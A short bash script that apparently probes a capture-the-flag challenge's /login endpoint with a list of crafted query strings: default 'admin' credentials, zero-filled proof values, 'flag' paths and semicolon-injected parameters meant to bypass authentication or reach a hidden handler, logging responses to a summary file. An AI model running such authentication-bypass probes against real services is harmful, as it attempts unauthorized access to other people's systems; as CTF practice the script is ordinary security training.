#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34148}"
out_dir="$(cd "$(dirname "$0")" && pwd)/login_params"
mkdir -p "$out_dir"

queries=(
  "/login?payload=test&proof=test"
  "/login?payload=admin&proof=admin"
  "/login?payload=admin&proof=00000000"
  "/login?payload=admin&proof=00000000000000000000000000000000"
  "/login?payload=admin&proof=0000000000000000000000000000000000000000000000000000000000000000"
  "/login?user=admin&proof=admin"
  "/login?username=admin&proof=admin"
  "/login?payload=flag&proof=flag"
  "/login?payload=/flag&proof=flag"
  "/login;name=auth?payload=admin&proof=admin"
  "/login;name=auth;handler=component?payload=admin&proof=admin"
  "/login?payload=admin;name=auth;handler=component&proof=admin"
  "/login?payload=admin&proof=admin;name=auth;handler=component"
)

{
  printf 'base=%s\n' "$base"
  i=0
  for q in "${queries[@]}"; do
    i=$((i + 1))
    body="$out_dir/$(printf '%02d' "$i").body"
    headers="$out_dir/$(printf '%02d' "$i").headers"
    : > "$body"
    : > "$headers"
    code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' "$base$q" || true)"
    printf '\n%s code=%s bytes=%s\n' "$q" "$code" "$(wc -c < "$body" | tr -d ' ')"
    awk 'BEGIN{IGNORECASE=1}/^(HTTP|Set-Cookie|Location|Content-Type|Content-Length)/{print}' "$headers"
    tr '\n' ' ' < "$body" | head -c 900
    printf '\n'
  done
} | tee "$out_dir/summary.txt"
